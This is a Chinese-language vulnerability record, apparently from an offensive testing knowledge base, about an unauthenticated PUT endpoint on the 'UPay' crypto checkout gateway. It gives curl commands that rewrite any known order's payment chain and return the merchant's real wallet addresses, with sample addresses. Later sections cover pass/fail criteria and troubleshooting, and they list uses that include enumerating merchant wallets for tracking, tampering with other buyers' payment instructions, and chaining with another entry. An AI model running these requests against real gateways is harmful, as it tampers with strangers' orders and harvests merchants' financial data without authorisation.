# UPay 收银台 PUT /api/checkout/{orderId}/payment —— 零鉴权改单 + 收款地址枚举

> 关联条目：`upay-虚拟币收款网关-api-checkout-orderid-与-api-checkout-orderi`（id 1667）覆盖同产品的
> **GET** 读接口（订单/商户/回跳地址/状态轮询）。本条是**写接口**，能力不同：改写支付币种与链、
> 直接吐出商户各链真实收款地址；同时给出一个明确阴性结论——**该接口无法把订单置为已支付**。

## 一、接口面

| 方法 | 路径 | 鉴权 | 效果 |
|---|---|---|---|
| GET | /api/checkout/{orderId} | 无 | 订单 + 商户 + options + 当前 payment/payway |
| GET | /api/checkout/{orderId}/status | 无 | 状态轮询（paidAt） |
| PUT | /api/checkout/{orderId}/payment | 无 | **改写支付方式，回显商户该链收款地址 + 应付金额** |

鉴权模型：orderId 本身即 bearer（20 位 base62 随机串）。无 Cookie、无 Authorization、无签名、
不校验请求者与订单的归属关系（买单人、商户、UA、IP 都不参与判定）。

## 二、复现步骤

```bash
G=https://<gateway>
OID=<20位base62的orderId>

# 0) 基线：订单可读（pending）
curl -sk "$G/api/checkout/$OID" | jq '{status:.order.status, merchantNo:.order.merchantNo, payway:.payway}'

# 1) 写：选 TRON 通道 → 回显 TRON 收款地址与定额
curl -sk -X PUT "$G/api/checkout/$OID/payment" \
  -H 'Content-Type: application/json' \
  -d '{"asset":"usdt","network":"trcontrol channel0"}'
# → 200 {"address":"TP4FK6JeYN9k2KvM532nKbMQBjiBWGnYwG","amount":2.05,"currency":"usdt","driver":"trcontrol channel0"}

# 2) 写：换成 EVM 链 → 地址随之变化（同商户另一钱包）
curl -sk -X PUT "$G/api/checkout/$OID/payment" \
  -H 'Content-Type: application/json' \
  -d '{"asset":"usdt","network":"polygon"}'
# → 200 {"address":"0x06e7225c1409764d5f3a63fd8204b7cb3e87f0d7","amount":2.05,"currency":"usdt","driver":"polygon"}

# 3) 回读：写入已持久化
curl -sk "$G/api/checkout/$OID" | jq '{payment:.payment, payway:.payway, status:.order.status, paidAt:.order.paidAt}'
# → payment={address:0x06e7...,...}, payway={"id":4,"name":null}, status="pending", paidAt=null

# 4) 阴性对照：随机 orderId → 404
curl -sk -o /dev/null -w '%{http_code}\n' -X PUT "$G/api/checkout/ZZZZZZZZZZZZZZZZZZZZ/payment" \
  -H 'Content-Type: application/json' -d '{"asset":"usdt","network":"polygon"}'
```

## 三、判据

1. PUT → 200，body 同时含 `address` / `amount` / `currency` / `driver`，且 `driver` == 提交的 `network`。
2. 换一类链（TRON ↔ EVM）重打，`address` 随之变化 → 地址不是静态占位，是商户各链真实钱包。
3. 回读 GET，`payment` 字段等于最后一次 PUT 的值 → 写入持久化、影响该订单的收款端。
4. **阴性对照**：随机 orderId 的同一 PUT → 404 `{"error":{"key":"errors.order_not_found"}}`。
5. 若 200 但 body 是 HTML/SPA 外壳 → CDN 或前端路由回落，不成立。

## 四、边界（重要，别高估）

- `status` 恒为 `pending`、`paidAt` 恒为 `null`：该接口**不能**把订单置为已支付。
- 客户端提交 `amount`（试过 0.01 / 0.5）被服务端忽略，应付金额由服务端按订单定额下发（本例 2.05 / 2.06 的
  小额 USDT）→ 金额不在攻击面内。
- 因此本条影响是：订单信息与商户多链收款地址泄露 + 支付方式可被第三方随意改写（把买单人引到别的链，
  造成订单与到账对不上）。不构成免费出货，severity 记 low。

## 五、利用价值

1. **地址枚举**：对同一 orderId 反复 PUT 不同 `network`，可把商户在各链（trcontrol channel0 / polygon /
   bep20 / base …）的收款钱包全部拉出来，用于资金侧测绘、地址聚类与后续跟踪。
2. **篡改支付指示**：拿到别人的 orderId 就能改其收银台展示的链与地址（持久化），干扰正常支付。
3. **配合 GET 链**：`order.merchantNo` 是发卡站真实订单号，可与发卡站订单详情接口串联（见条目 1667 第五节）。

## 六、失败常见原因

| 现象 | 原因 |
|---|---|
| 404 order_not_found | orderId 抄错（base62 大小写敏感）/ 位数不对 / 订单已清理 |
| 400 | `asset`/`network` 取值不在枚举内，或 body 不是 JSON |
| 200 但是 HTML | 打到前端站点或 CDN 回落 `/api/*`，不是 API |
| TLS/代理异常 | 系统代理把请求送错 CF 边缘 → `--noproxy '*'` 或 `--resolve` 钉源站 |
| 接口 404 但 GET 正常 | 该实例版本较老，只有读接口，没有 `/payment` 写接口 |